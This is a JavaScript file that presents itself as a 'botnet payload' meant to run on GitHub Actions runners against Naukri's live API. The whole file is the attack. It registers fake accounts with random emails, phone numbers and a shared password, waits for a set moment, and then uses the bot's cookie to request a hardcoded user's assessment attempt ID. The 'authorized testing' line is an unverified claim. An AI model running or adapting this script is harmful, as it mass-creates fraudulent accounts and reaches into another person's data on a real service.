// payload.js — GitHub Actions botnet payload (authorized testing).
// Steps: (1) create a fresh Naukri account via the resman /account API
//        (random mobile + email), (2) wait for the target Unix timestamp
//        (SCHEDULE_TS env var), (3) fire
//        GET /quests/aiq26/users/352700066/attempts/current?r=<rand>
//        with the account cookie + campaign headers,
//        (4) print the returned attemptId or error.
const RESMAN = 'https://www.naukri.com/cloudgateway-mynaukri/resman-aggregator-services/v0';
const ASSESS = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-assessment-services/v0';
const TARGET_USER = '352700066';

const randInt = (n) => Math.floor(Math.random() * n);

async function createAccount() {
  const email = `bot.${Date.now()}.${randInt(100000000)}@gmail.com`;
  const mobile = '9' + String(100000000 + randInt(899999999));
  const r = await fetch(`${RESMAN}/account`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', appid: '309', systemid: '104' },
    body: JSON.stringify({ name: 'Bot', email, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true })
  });
  const setCookies = (r.headers.getSetCookie && r.headers.getSetCookie()) || [];
  const cookie = setCookies.map((c) => c.split(';')[0]).join('; ');
  return cookie;
}

async function main() {
  const cookie = await createAccount();

  const ts = Number(process.env.SCHEDULE_TS || '0');
  const target = ts * 1000;
  while (Date.now() < target) { /* spin until the target millisecond */ }

  const u = new URL(`${ASSESS}/quests/aiq26/users/${TARGET_USER}/attempts/current`);
  u.searchParams.set('r', `${Date.now()}_${randInt(1000000)}`);

  const res = await fetch(u.toString(), {
    method: 'GET',
    headers: {
      'Content-Type': 'application/json',
      appid: '309',
      systemid: 'naukri-campus',
      ...(cookie ? { Cookie: cookie } : {})
    }
  });
  const t = await res.text();
  let j = null;
  try { j = JSON.parse(t); } catch (e) { /* not json */ }
  if (j && (j.attemptId || (j.data && j.data.attemptId))) {
    console.log('ATTEMPT_ID=' + (j.attemptId || j.data.attemptId));
  } else {
    console.log('NO_ATTEMPT_ID status=' + res.status + ' body=' + t.slice(0, 200));
  }
}

main().catch((e) => { console.error('PAYLOAD_ERROR ' + String(e)); process.exit(1); });
